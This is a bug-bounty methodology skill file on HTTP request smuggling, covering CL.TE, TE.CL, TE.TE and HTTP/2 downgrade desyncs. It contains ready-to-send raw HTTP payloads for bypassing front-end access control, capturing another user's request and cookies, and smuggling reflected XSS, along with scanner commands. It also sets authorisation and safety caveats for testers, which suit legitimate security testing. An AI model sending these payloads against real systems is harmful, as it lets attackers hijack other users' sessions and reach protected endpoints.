---
name: bb-request-smuggling
description: "Parsing desync: CL.TE, TE.CL and H2 variants, hijack and cache poison."
---

# HTTP Request Smuggling & Desync — Bug Bounty Skill

## Overview

Request smuggling is a **disagreement between two HTTP parsers** sitting in series. When a front end
(CDN, load balancer, reverse proxy) and a back end resolve a request's boundaries differently, the
front end forwards what it reads as one request while the back end sees two. The smuggled second
request is then attributed to **the next client on the reused connection**.

That attribution is the whole risk. It lets an attacker prefix a victim's request, bypass front-end
controls, poison the connection, and capture other users' traffic.

**The bug is not a flaw in one server — it is the gap between two.** Both can be individually
compliant and still disagree. The conditions required:

1. Requests pass through **more than one HTTP parser in series**.
2. Connections between hops are **kept alive and reused across clients**.

Without connection reuse, a desync has nowhere to land. Map the reuse before you invest in payloads.

Body length can be stated more than one way — `Content-Length` (CL) and `Transfer-Encoding: chunked`
(TE) — and smuggling happens when two hops resolve a **conflict** between them differently.

### The four classic desync classes

| Class | Front end | Back end | Result |
|---|---|---|---|
| **CL.TE** | honours `Content-Length` | honours `Transfer-Encoding` | front sends all; back ends the body early, remainder becomes the next request |
| **TE.CL** | honours `Transfer-Encoding` | honours `Content-Length` | front ends early; back reads fewer bytes, the rest prefixes the next request |
| **TE.TE** | both honour TE | one is obfuscated | an obfuscated header makes one hop ignore TE, collapsing to CL.TE or TE.CL |
| **H2.CL / H2.TE** | HTTP/2 | HTTP/1.1 or CL-based | the downgrade loses or keeps framing the back end reinterprets |

## Techniques & Methodology

### 1. Map the chain and find the reused connections

Identify every hop (edge, proxy, balancer, cache, origin) and where connections are kept alive and
shared across users:

```bash
# identify the front-end proxy / CDN
curl -s -I "https://target.example.com/" | grep -iE \
  "(server|via|x-served-by|x-cache|cf-ray|x-amz|x-varnish)"
```

Common architectures that desync:

```
Cloudflare  -> Nginx -> application
AWS ALB     -> Apache -> application
HAProxy     -> Gunicorn -> Python application
Nginx       -> Node.js/Express
Akamai      -> IIS -> .NET application
```

Check protocol versions, since HTTP/2 downgraded to HTTP/1.1 is where H2 desyncs live:

```bash
curl -s -I --http1.1 "https://target.example.com/" | head -1
curl -s -I --http2  "https://target.example.com/" | head -1
```

### 2. Confirm the chain accepts ambiguous framing

If the front end **normalises or rejects** conflicting length signals, the class is closed. Test
whether it passes them through:

```bash
curl -s -X POST \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "0\r\n\r\n" \
  "https://target.example.com/" -w "%{http_code}"
```

### 3. Detect CL.TE — by time first

Disable Burp's **"Update Content-Length"** option in Repeater so your framing survives. Send a request
where the front end reads the full `Content-Length` and the back end sees a complete chunked terminator
immediately:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

If the back end reads chunked framing, `0\r\n\r\n` ends the body and `SMUGGLED` begins the next request.

**Timing detection** is safer than a functional probe: if the back end is waiting for more chunk data,
the response is delayed. A delay of several seconds indicates CL.TE:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

### 4. Detect TE.CL — by a differential response

The front end reads chunked and ends early; the back end reads the shorter `Content-Length`:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

A more reliable tell is a **differential error**: the next request is prefixed with leftover bytes and
returns an unexpected `400`/`405`:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

The front end (TE) reads `0\r\n\r\n` and sees the end; the back end (CL) reads 6 bytes, `0\r\nX\r\n`,
and the next request is prefixed with `X` — producing an error that should not occur.

### 5. Obfuscate the TE header to force a desync (TE.TE)

When both hops honour `Transfer-Encoding`, make one of them *not* recognise it:

```
Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding: chunked
Transfer-Encoding: identity

Transfer-Encoding: chunked
Transfer-Encoding:chunked          (missing space)

Transfer-Encoding: xchunked
Transfer-Encoding: chunked\t       (trailing tab)
Transfer-Encoding: \r\nchunked
```

The space- and case-obfuscation variants are the most productive.

### 6. Test the HTTP/2 downgrade (H2.CL / H2.TE)

Many CDNs accept HTTP/2 from the client and forward **HTTP/1.1** to the origin, which is where H2
desyncs appear. Two shapes:

- **H2.CL** — send an HTTP/2 request where the declared content length disagrees with the body.
- **H2.TE** — inject `Transfer-Encoding: chunked` as a header. HTTP/2 forbids it, but some front ends
  strip it from HTTP/1.1 and not from HTTP/2, so it reaches the back end.

```
# in Burp: enable HTTP/2 in Repeater (Inspector -> HTTP/2), then build a
# request whose CL conflicts with the actual body, or add a TE header that
# the front end does not strip before forwarding.
```

Also test HTTP/2 **CONNECT** tunnelling to bypass front-end controls, and connection poisoning when the
front end multiplexes several users onto one upstream HTTP/2 connection.

### 7. Build the three payload classes that matter

**Bypass front-end access control** — the smuggled request is handled by the back end directly:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 56
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.example.com
Foo: x
```

**Capture another user's request** — store the *next* request, including its cookies and headers, in a
place you can read:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 130
Transfer-Encoding: chunked

0

POST /api/comments HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 400

body=
```

The next legitimate user's request is appended to `body=` and stored as a comment, exposing their
session.

**Escalate to reflected XSS at scale** — the smuggled request is reflected into the next user's
response:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 150
Transfer-Encoding: chunked

0

GET /search?q=<script>alert(document.cookie)</script> HTTP/1.1
Host: target.example.com
Content-Length: 10
Foo: x
```

## Payload / Script Library

Front-end identification:

```bash
curl -s -I "https://target.example.com/" | grep -iE \
  "(server|via|x-served-by|x-cache|cf-ray|x-amz|x-varnish)"
```

CL.TE probe with timing detection:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

TE.CL probe with a differential-error tell:

```http
POST / HTTP/1.1
Host: target.example.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

TE.TE obfuscation variants:

```
Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding: chunked
Transfer-Encoding: identity

Transfer-Encoding: chunked
Transfer-Encoding:chunked

Transfer-Encoding: chunked\t
```

Access-control bypass via a smuggled prefix, and the equivalent request-capture and XSS variants, are
given in full in the methodology section above.

Tooling invocations:

```bash
# smuggler.py
git clone https://github.com/defparam/smuggler.git && cd smuggler
python3 smuggler.py -u "https://target.example.com/" -m GET POST

# h2cSmuggler, for the HTTP/2 cleartext upgrade
git clone https://github.com/BishopFox/h2cSmuggler.git
python3 h2csmuggler.py -x "https://target.example.com/" "https://target.example.com/admin"
```

In Burp: install **HTTP Request Smuggler** from the BApp Store, then
`right-click target > Extensions > HTTP Request Smuggler > Smuggle probe`, and read results under
`Scanner > Issue Activity`.

## Tools

- **Burp Suite Repeater** — with **"Update Content-Length" disabled**, so your framing survives.
  This single setting is the difference between a working probe and a normalised one.
- **Burp HTTP Request Smuggler** extension — automated probing for CL.TE, TE.CL, TE.TE and H2
  variants, plus timing-based detection.
- **smuggler.py** (defparam) — standalone scanner over several methods.
- **h2cSmuggler** (BishopFox) — HTTP/2 cleartext upgrade smuggling and front-end-control bypass.
- **Turbo Intruder** — sending request pairs at controlled intervals, which matters because a smuggled
  prefix only affects the *next* request.
- **`curl`** — manual framing control and header inspection.

## Testing Checklist

- [ ] Map every hop in the chain and identify where connections are reused across clients.
- [ ] Determine the front-end protocol and whether it downgrades HTTP/2 to HTTP/1.1.
- [ ] Test whether the front end rejects or passes through conflicting CL/TE signals.
- [ ] Probe CL.TE with a timing-based payload first (safest).
- [ ] Probe TE.CL with a differential-response payload.
- [ ] Try the TE.TE obfuscation variants (space, case, duplicate, tab).
- [ ] Test H2.CL and H2.TE via the HTTP/2 downgrade.
- [ ] Test HTTP/2 CONNECT tunnelling.
- [ ] Confirm a bypass of front-end access control with a smuggled admin request.
- [ ] Confirm request capture by smuggling a request that stores the next user's headers.
- [ ] Confirm XSS escalation by smuggling a reflected payload into the next response.
- [ ] Re-test after any fix — partial fixes are the norm in this class.

## Notes & Edge Cases

- **Do not target other users' live requests.** A smuggling probe affects whoever is next on the
  connection. Keep every experiment on your own traffic, and stop as soon as you have proof — this is
  the class where an aggressive test can damage real users.
- **A delay is a finding; an outage is not.** The timing probe is preferred precisely because it
  confirms the desync without needing to smuggle a functional request.
- **Both parsers can be standards-compliant and still disagree.** Do not accept "our server is
  standard" as a negative — that is exactly the condition the class describes.
- **Connection reuse is the precondition.** If every request gets a fresh upstream connection, there is
  no victim for the smuggled prefix. Verify reuse before reporting an unexploitable desync.
- **HTTP/2 makes it worse, not better.** The downgrade to HTTP/1.1 at the origin re-introduces framing
  ambiguity that HTTP/2 was supposed to remove.
- **Fixes are frequently partial.** A vendor patch on one hop often leaves a different desync between
  the new hop pair. Re-test the whole chain after a fix, including H2 variants.
- **Front-end normalisation is the real fix**, not blocking payload strings. If the front end rejects
  conflicting length signals outright, the class is closed regardless of payload.
- **Report the chain, not one server.** Name the two hops that disagree and the framing each honours —
  a report that blames "the server" will not get fixed.
- **Some programs treat smuggling as out of scope or as a DoS risk.** Confirm you have authorisation
  for active probing before sending anything beyond a timing probe.
